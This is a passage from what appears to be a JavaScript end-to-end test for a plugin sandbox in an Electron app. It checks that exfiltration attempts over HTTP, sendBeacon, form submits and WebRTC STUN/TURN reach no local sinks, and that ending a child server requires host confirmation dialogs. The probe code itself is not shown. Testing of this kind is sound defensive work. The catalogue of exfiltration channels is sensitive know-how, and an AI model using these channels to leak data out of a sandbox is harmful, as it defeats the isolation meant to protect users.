  await sleep(1500)
  const outside = network.filter(item => item.event === 'request' && !item.url.startsWith('agent-pets://'))
  const failedIds = new Set(network.filter(item => item.event === 'failed').map(item => item.id))
  const responses = network.filter(item => item.event === 'response' && !item.url.startsWith('agent-pets://'))
  const reachedNetwork = outside.filter(item => !failedIds.has(item.id))
  console.log('exfil attempt results:', JSON.stringify(probe, null, 2))
  console.log('requests outside agent-pets://:', JSON.stringify(outside.map(item => ({ url: item.url, failed: failedIds.has(item.id), reason: network.find(other => other.id === item.id && other.event === 'failed')?.reason }))))
  console.log('sink http hits:', JSON.stringify(sink.hits), 'udp packet sizes:', JSON.stringify(sink.udp), 'TURN usernames seen:', JSON.stringify(sink.usernames), 'tcp:', JSON.stringify(sink.tcp))
  const open = Object.entries(probe).filter(([name, value]) => !/^url/.test(name) && !/^blocked|still-on-page/.test(String(value)) && !name.startsWith('sendBeacon'))
  check('local HTTP sink received zero requests', sink.hits.length === 0, JSON.stringify(sink.hits))
  check('local UDP sink (WebRTC STUN/TURN) received zero packets', sink.udp.length === 0, `${sink.udp.length} packets, TURN usernames ${JSON.stringify(sink.usernames)}`)
  check('local TCP sink (WebRTC TURN over TCP) received zero connections', sink.tcp.connections === 0, JSON.stringify(sink.tcp))
  check('no response was received from any non-package URL', responses.length === 0, JSON.stringify(responses))
  check('page never navigated away (form submit)', probe.urlBeforeForms === probe.urlAfter, probe.urlAfter)
  check('every request that left the page was cancelled before a response', reachedNetwork.length === 0, JSON.stringify(reachedNetwork))
  check('every channel reported blocked (sendBeacon only reports queueing)', open.length === 0, JSON.stringify(open))
  const dialogsAfter = await mainEval('globalThis.__agentPetsE2E.messageBoxCalls.length')
  check('no dialog was shown', dialogsBefore === 0 && dialogsAfter === 0, `${dialogsBefore}/${dialogsAfter}`)

  const wanted = `:${second.port}`
  const notification = await waitFor('new dev server notification', async () => {
    const result = await panel('return await window.electronAPI.listPluginNotifications()')
    return result?.value?.map(record => record.item).find(item => item.pluginId === PLUGIN_ID && String(item.body).includes(wanted)) ?? null
  }, NOTIFICATION_TIMEOUT_MS)
  check('worker posted a plain-text notification for the new server', !notification.link && String(notification.body).includes(wanted), JSON.stringify({ title: notification.title, body: notification.body }))
  const notifications = await panel('return await window.electronAPI.listPluginNotifications()')
  const baselineLeak = notifications.value.map(record => record.item).filter(item => item.pluginId === PLUGIN_ID && String(item.body).includes(`:${fixture.port}`))
  check('the baseline poll did not notify about the pre-existing server', baselineLeak.length === 0, JSON.stringify(baselineLeak.map(item => item.body)))

  const rejection = await view.evaluate(`(async () => {
    const api = window.agentPetsPlugin
    const { entries } = await api.ports.list()
    try { await api.ports.openInBrowser(entries[0].id); return { resolved: true } } catch (error) {
      return { resolved: false, isError: error instanceof Error, code: error.code, message: error.message }
    }
  })()`)
  check('a panel-page rejection is an Error in the page world carrying error.code', rejection.resolved === false && rejection.isError === true && rejection.code === 'denied' && rejection.message === 'denied', JSON.stringify(rejection))

  await terminateScenarios(view)
  view.close()
  await redTeamProbes(panel)
}

async function terminateScenarios(view) {
  const endSelector = port => `.port-row[data-port="${port}"] .end`
  const statusText = () => view.evaluate(`document.querySelector('#status').textContent`)
  const dialogCount = () => mainEval('globalThis.__agentPetsE2E.messageBoxCalls.length')
  // 清單每插件每 60 秒最多載入 12 次，token 效期 30 秒；所以只在上次載入超過 12 秒時才重新載入，並等到該列被換成新的元素。
  let lastLoadAt = 0
  async function refreshRow(port) {
    if (Date.now() - lastLoadAt < 12_000 && await view.evaluate(`!!document.querySelector('.port-row[data-port="${port}"] .end')`)) return
    await view.evaluate(`document.querySelector('.port-row[data-port="${port}"]')?.setAttribute('data-stale', '1'); document.querySelector('#refresh').click(); true`)
    await waitFor(`refreshed row ${port}`, () => view.evaluate(`(() => { const row = document.querySelector('.port-row[data-port="${port}"]'); return !!row && !row.hasAttribute('data-stale') && !!row.querySelector('.end') })()`), 60_000)
      .catch(async error => fail(`${error.message}; status=${await statusText()} row=${await view.evaluate(`document.querySelector('.port-row[data-port="${port}"]')?.outerHTML ?? null`)}`))
    lastLoadAt = Date.now()
  }
  async function clickEnd(port, pattern, { reload = true } = {}) {
    if (reload) await refreshRow(port)
    await view.evaluate(`document.querySelector('#status').textContent = ''; true`)
    await trustedClick(view, endSelector(port))
    return waitFor(`status after ending ${port}`, async () => {
      const text = await statusText()
      return pattern.test(text) ? text : null
    }, 90_000)
  }
  const CANCELLED = /(已取消|Cancelled)/
  const ENDED = /(已結束|Ended)/

  const keep = await startChildServer()
  // 清單有 5 秒快取；等過 TTL 再重新載入，才一定看得到剛啟動的子程序。
  await sleep(6_000)
  await refreshRow(keep.port)
  check('an end button is shown for our own child server', await view.evaluate(`!!document.querySelector('${endSelector(keep.port)}')`))
  const dialogsBefore = await dialogCount()
  await clickEnd(keep.port, CANCELLED)
  const dialogs = await mainEval('globalThis.__agentPetsE2E.messageBoxCalls.slice()')
  const confirmDialog = dialogs.at(-1)
  check('cancel path shows exactly one host dialog naming the port, process and pid', dialogs.length === dialogsBefore + 1 && confirmDialog.message.includes(String(keep.port)) && confirmDialog.message.includes(String(keep.pid)) && confirmDialog.message.includes('node'), JSON.stringify(confirmDialog))
  check('the confirmation dialog shows the executable path the host collected', confirmDialog.message.includes(process.execPath), confirmDialog.message)
  check('dialog buttons are [cancel, end] so the default focus is cancel', confirmDialog.buttons.length === 2, JSON.stringify(confirmDialog.buttons))
  check('cancelling leaves the server running', isAlive(keep.pid))

  const victim = await startChildServer()
  await sleep(6_000)
  await refreshRow(victim.port)
  // Windows 上不帶 /F 的 taskkill 通常結束不了主控台程式，會出現第二個強制結束確認框，所以排兩次「確認」。
  await mainEval('globalThis.__agentPetsE2E.messageBoxResponses.push(1, 1); true')
  const before = await dialogCount()
  await clickEnd(victim.port, ENDED)
  lastLoadAt = Date.now()
  await mainEval('globalThis.__agentPetsE2E.messageBoxResponses.length = 0; true')
  await Promise.race([victim.exited, sleep(15_000)])
  check('confirming ends exactly the chosen child server', !isAlive(victim.pid) && isAlive(keep.pid), `victim alive=${isAlive(victim.pid)} keep alive=${isAlive(keep.pid)}`)
  check('the driver and the app were not ended', isAlive(process.pid) && appPid !== null && isAlive(appPid))
  const used = (await dialogCount()) - before
  check('one dialog on POSIX, one or two on Windows (second one force-ends)', process.platform === 'win32' ? used >= 1 && used <= 2 : used === 1, used)

  await mainEval('globalThis.__agentPetsE2E.messageBoxResponses.length = 0; true')
  await clickEnd(keep.port, CANCELLED)
  await clickEnd(keep.port, CANCELLED)
  await clickEnd(keep.port, CANCELLED)
  const beforeLocked = await dialogCount()
  const denied = await clickEnd(keep.port, /(denied)/, { reload: false })
  const afterLocked = await dialogCount()
  check('after three consecutive cancels the next call is denied without a dialog', beforeLocked === afterLocked, `${beforeLocked}/${afterLocked} status=${denied}`)
  check('the locked-out call left the server running', isAlive(keep.pid))
}

const printLogTail = () => { console.error('--- app log tail ---'); console.error(log.split('\n').slice(-40).join('\n')) }
function teardown() {
  for (const server of servers) { try { server.close() } catch {} }
  killChildren()
  killApp()
  try { removeRoot() } catch (error) { console.error(`could not remove temp root: ${error.message}`) }
}
const watchdog = setTimeout(() => {
  console.error('E2E FAIL: watchdog fired')
  printLogTail()
  teardown()
  process.exit(1)
}, WATCHDOG_MS)

try {
  await main()
} catch (error) {
  process.exitCode = 1
  console.error(`E2E FAIL: ${error.message}`)
  printLogTail()
} finally {
  clearTimeout(watchdog)
  teardown()
}
const failed = checks.filter(item => !item.ok)
console.log(`${checks.length - failed.length}/${checks.length} checks passed`)
if (failed.length > 0) process.exitCode = 1
